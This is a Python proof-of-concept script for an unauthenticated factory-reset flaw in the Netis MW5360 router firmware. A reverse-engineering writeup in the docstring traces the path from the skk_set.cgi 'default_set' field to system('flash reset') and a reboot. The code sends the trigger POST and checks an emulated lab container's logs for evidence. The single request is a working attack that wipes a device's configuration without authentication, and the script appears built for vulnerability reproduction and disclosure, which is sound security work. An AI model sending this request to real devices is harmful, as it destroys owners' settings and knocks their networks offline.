#!/usr/bin/env python3
"""VULN-mw5360-28 - Netis Systems MW5360 V1.0.1.7563 unauthenticated factory
reset / reboot via skk_set.cgi `default_set` (CWE-306).

Vendor /bin/netis.cgi (MIPS32-LE).  POST /cgi-bin/skk_set.cgi ->
skk_set (0x419790) -> loop_set (0x4193b4).  Setter-table entry 63 is

    {"default_set", default_set (0x414edc), 0, 0, 0}       (table 0x43b2a0)

default_set (0x414edc) only does:

    0x414efc  system("flash reset")        (0x427a0c = "flash reset")
    0x414f04  return 0x7f

`/bin/flash reset` is the vendor flash tool's factory-reset command
(its usage text: "reset -- reset current setting to default").

skk_set then treats return value 0x7f specially (0x4197f8..0x4198a8):

    apmib_update(4)          # save MIB back to flash
    USB_Device_Down()
    RunSystemCmd("reboot")   # 0x428384 = "reboot"

Nothing in this path checks a session: skk_set.cgi is flags=1 and the
default MIB lets IGD_GetCgiHandler 0x407900 through without a Cookie, so
an unauthenticated request carrying a field named `default_set` wipes the
device configuration and reboots it.

Two fields, one line:
  - `default_set` -> factory reset + reboot
  - the 0x7f return is observable in the CGI's own log
    (`[loop_set,3359] ret=127, MAP[63].name=default_set`).

Lab observation: boa's CGI log (/var/log/boa.log) is read with `docker exec`.
In the container `/bin/flash reset` cannot touch a flash device (no MTD), so
the vendor binary dies with SIGBUS and qemu logs
`uncaught target signal 10 (Bus error)` -- that line is the proof the
factory-reset command really was launched.  On real hardware the same
command resets the configuration.  The subsequent reboot branch prints the
libapmib lines (`killall: usb_inet ...`, `/proc/reset_lte`).

Checks (all must hold for PASS):
  1. baseline: the log has no `default_set` marker / ret=127 line for it;
  2. no session: skk_get routerState login_flag=0 (no Cookie sent);
  3. control: a benign quick_set request -> ["SUCCESS"], no default_set
     marker and no ret=127 line added;
  4. trigger: POST default_set=1 -> the log gains the default_set marker,
     the ret=127 line, the flash SIGBUS line and the reboot-branch lines.

Usage:
    python3 poc/vuln-mw5360-28-unauth-factory-reset.py --target http://127.0.0.1:56454
    REPRO_NONCE=RV-... python3 poc/vuln-mw5360-28-unauth-factory-reset.py --target 127.0.0.1 --port 56454
"""
import argparse
import os
import re
import subprocess
import sys
import time
import traceback
import urllib.error
import urllib.parse
import urllib.request

STATE_QUERY = "/cgi-bin/skk_get.cgi?mode_name=skk_get&wl_link=0&app=routerState"
SET_PATH = "/cgi-bin/skk_set.cgi"
LOG = "/var/log/boa.log"

MARKER = "----------[default_set=1]-----------"
RET_LINE = "[loop_set,3359] ret=127, MAP[63].name=default_set"
FLASH_BUS = "uncaught target signal 10 (Bus error)"
REBOOT_LINE = "killall: usb_inet"


def nonce():
    return os.environ.get("REPRO_NONCE", "").strip()


def http_request(url, method="GET", headers=None, data=None, timeout=10):
    opener = urllib.request.build_opener(urllib.request.ProxyHandler({}))
    req = urllib.request.Request(url, method=method, data=data)
    for k, v in (headers or {}).items():
        req.add_header(k, v)
    n = nonce()
    if n and not any(k.lower() == "x-repro-nonce" for k in (headers or {})):
        req.add_header("X-Repro-Nonce", n)
    try:
        with opener.open(req, timeout=timeout) as resp:
            return resp.status, resp.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")
    except Exception as e:
        return 0, f"<request failed: {e}>"


def parse_target(target, port_arg):
    t = target.strip()
    for p in ("http://", "https://"):
        if t.startswith(p):
            t = t[len(p):]
    t = t.rstrip("/")
    if "/" in t:
        t = t.split("/", 1)[0]
    host, port = t, port_arg
    if ":" in t and not t.startswith("["):
        h, p = t.rsplit(":", 1)
        if p.isdigit():
            host, port = h, int(p)
    if port is None:
        port = 80
    return host, int(port)


def find_container(port):
    """Lab helper: find the docker container whose published port is `port`."""
    try:
        r = subprocess.run(["docker", "ps", "--format", "{{.Names}} {{.Ports}}"],
                           capture_output=True, text=True, timeout=10)
    except Exception as e:
        return None, f"docker ps failed: {e}"
    for line in r.stdout.splitlines():
        if f":{port}->" in line:
            return line.split()[0], "ok"
    return None, "no container publishes that port"


def dexe(container, sh):
    try:
        r = subprocess.run(["docker", "exec", container, "/hostbin/busybox", "sh", "-c", sh],
                           capture_output=True, text=True, timeout=15)
        return r.returncode, (r.stdout or "") + (r.stderr or "")
    except Exception as e:
        return 1, f"docker exec failed: {e}"


def log_count(container, pat):
    rc, out = dexe(container, f"grep -F -c -e '{pat}' {LOG} 2>/dev/null || true")
    for line in out.splitlines():
        line = line.strip()
        if line.isdigit():
            return int(line)
    return 0


class Checks:
    def __init__(self):
        self.items = []

    def add(self, name, ok, evidence=""):
        ok = bool(ok)
        self.items.append({"name": name, "ok": ok, "evidence": str(evidence)[:400]})
        print(("[PASS] " if ok else "[FAIL] ") + name + (": " + str(evidence)[:400] if evidence else ""))
        return ok

    @property
    def all_ok(self):
        return bool(self.items) and all(i["ok"] for i in self.items)


def finish(verdict, evidence, code=None):
    verdict = verdict if verdict in ("PASS", "FAIL", "UNVERIFIED") else "UNVERIFIED"
    evidence = str(evidence).replace("\n", " ").strip()
    if verdict == "PASS" and not evidence:
        verdict, evidence = "FAIL", "PASS 缺少证据说明"
    print(f"REPRO_VERDICT: {verdict} {evidence}")
    if code is None:
        code = 0 if verdict == "PASS" else (4 if verdict == "UNVERIFIED" else 1)
    sys.exit(code)


def post_skk_set(base, fields):
    payload = urllib.parse.urlencode(fields).encode()
    return http_request(
        f"{base}{SET_PATH}", method="POST",
        headers={"Content-Type": "application/x-www-form-urlencoded"},
        data=payload)


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", required=True, help="host:port or http://host:port")
    ap.add_argument("--port", type=int, default=None)
    ap.add_argument("--container", default=None)
    ap.add_argument("--json", action="store_true")
    args = ap.parse_args()

    host, port = parse_target(args.target, args.port)
    base = f"http://{host}:{port}"
    n = nonce()
    print(f"target={base} nonce={n or '-'}")

    container = args.container
    if not container:
        container, why = find_container(port)
        if container is None:
            print(f"[FAIL] find container for port {port}: {why}")
            finish("UNVERIFIED", f"cannot locate lab container publishing port {port}: {why}")
    print(f"container={container}")

    checks = Checks()

    # 1) baseline counts (the log may already contain old runs; compare deltas)
    c_marker0 = log_count(container, MARKER)
    c_ret0 = log_count(container, RET_LINE)
    c_bus0 = log_count(container, FLASH_BUS)
    c_usb0 = log_count(container, REBOOT_LINE)
    checks.add("baseline: no default_set/ret=127 marker in log yet",
               c_marker0 == 0 and c_ret0 == 0 and c_bus0 == 0,
               f"marker={c_marker0} ret127={c_ret0} flash_bus={c_bus0}")

    # 2) unauthenticated
    st, body = http_request(f"{base}{STATE_QUERY}")
    m = re.search(r'"login_flag"\s*:\s*"([^"]+)"', body)
    lf = m.group(1) if m else "?"
    checks.add("unauthenticated: routerState login_flag=0 (no Cookie sent)",
               st == 200 and lf == "0", f"HTTP {st} login_flag={lf}")

    # 3) control: benign skk_set call
    st, body = post_skk_set(base, {"quick_set": "1", "domainName": "netis.cc"})
    time.sleep(0.5)
    c_marker1 = log_count(container, MARKER)
    c_ret1 = log_count(container, RET_LINE)
    checks.add("control: benign quick_set=1&domainName=netis.cc -> SUCCESS, no default_set/reset lines",
               st == 200 and "SUCCESS" in body and c_marker1 == c_marker0 and c_ret1 == c_ret0,
               f"HTTP {st} body={body.strip()[:40]!r} marker {c_marker0}->{c_marker1} ret127 {c_ret0}->{c_ret1}")

    # 4) trigger
    st, body = post_skk_set(base, {"default_set": "1"})
    print(f"trigger: POST {SET_PATH} default_set=1 -> HTTP {st} body={body.strip()[:60]!r}")
    c_marker2 = c_ret2 = c_bus2 = c_usb2 = 0
    for _ in range(15):
        c_marker2 = log_count(container, MARKER)
        c_ret2 = log_count(container, RET_LINE)
        c_bus2 = log_count(container, FLASH_BUS)
        c_usb2 = log_count(container, REBOOT_LINE)
        if c_marker2 > c_marker0 and c_ret2 > c_ret0 and c_bus2 > c_bus0 and c_usb2 > c_usb0:
            break
        time.sleep(0.3)
    checks.add("trigger: default_set handler ran (log marker + ret=127 = factory-reset value 0x7f)",
               c_marker2 == c_marker0 + 1 and c_ret2 == c_ret0 + 1,
               f"marker {c_marker0}->{c_marker2} ret127 {c_ret0}->{c_ret2}")
    checks.add("trigger: /bin/flash launched (SIGBUS in lab, no MTD) -> factory-reset command ran",
               c_bus2 == c_bus0 + 1,
               f"flash_bus {c_bus0}->{c_bus2}")
    checks.add("trigger: skk_set 0x7f branch executed (libapmib usb_inet/reboot lines)",
               c_usb2 == c_usb0 + 1,
               f"usb_inet {c_usb0}->{c_usb2}")

    if args.json:
        import json
        print(json.dumps({"checks": checks.items, "container": container}, ensure_ascii=False, indent=2))

    ev = (f"unauth POST {SET_PATH} default_set=1 -> loop_set ret=127 (0x7f) for default_set: "
          f"handler ran system(\"flash reset\") (log: {FLASH_BUS}) and skk_set entered its 0x7f branch "
          f"(apmib_update + USB_Device_Down + RunSystemCmd(\"reboot\"); log: killall usb_inet); "
          f"benign quick_set control added none of these; login_flag=0")
    finish("PASS" if checks.all_ok else "FAIL", ev)


if __name__ == "__main__":
    try:
        main()
    except SystemExit:
        raise
    except Exception as e:
        traceback.print_exc()
        finish("FAIL", f"PoC 异常: {type(e).__name__}: {e}")
